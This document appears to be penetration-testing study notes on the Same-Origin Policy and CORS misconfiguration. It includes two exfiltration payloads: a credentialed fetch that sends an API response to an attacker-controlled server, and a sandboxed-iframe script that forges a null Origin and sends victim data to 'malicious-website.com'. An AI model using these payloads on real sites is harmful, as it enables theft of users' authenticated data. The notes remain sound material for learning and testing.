# Cross-Origin Resource Sharing (CORS)

## Same-Origin Policy (SOP)

Generally, loading cross-site resources is allowed (images, video, audio) but Javascript is prevented from accessing their content with some exceptions:

- Cross-domain iframes or windows `location` and `location.href` are **writable** but not readable
- Cross-domain `window.length` (number of frames) and `window.closed` are **readable** but not writable.
- It's possible to cross-domain use the `replace` function on the `location` object.
- Some functions such as `window.close`, `window.blur` and `window.focus` are allowed cross-domain.
- The `postMessage` function can be used to send cross-domain messages to iframes or windows.

Due to legacy requirements, the same-origin policy is more relaxed when dealing with cookies, so **they are often accessible from all subdomains of a site** even though each subdomain is technically a different origin. Partially mitigated by the `HttpOnly` cookie attribute.

It's possible to relax same-origin policy using `document.domain` by setting a specific domain for both the cross-site sites for which SOP is being relaxed. 

If an attacker has control on the `document.domain`, can manipulate to allow cross-domain interactions toward a domain he controls.

## CORS Exploitation

`GET`and  `HEAD` requests do not generally require a preflight `OPTION` request.

- `POST` requests using non-standard content type such as `application/json` **will** generate a preflight request to the server. 
- Instead, content types such as `application/x-www-form-urlencoded` or `multipart/form-data` **will not**.

This is relevant since a server may accept arbitrary origins for `POST` requests **but not** for `OPTIONS` requests:

- If that's the case, only `POST` with standard content types can be exploited.

Exploit CORS misconfiguration with `fetch` to exfiltrate data to an attacker controlled server:

```javascript
fetch("http://concord:8001/api/service/console/whoami", {
		credentials: 'include'
	})
	.then(async (response) => {
		let data = await response.text();
		fetch("http://<attacker controlled server>/?data=" + atob(data))
	})
```


`Access-Control-Allow-Origin` (ACAO) is set to null for:

- Cross-origin redirects
- Requests from serialized data
- Requests using non-hierarchical schemes such as `file:` or `data:`
- Sandboxed cross-origin requests

It's possible to use sandboxed `iframe` to generate a cross-origin request with the `null` Origin:

```html
<iframe sandbox="allow-scripts allow-top-navigation allow-forms" src="data:text/html,<script>
var req = new XMLHttpRequest();
req.onload = reqListener;
req.open('get','vulnerable-website.com/sensitive-victim-data',true);
req.withCredentials = true;
req.send();

function reqListener() {
location='malicious-website.com/log?key='+this.responseText;
};
</script>"></iframe>
```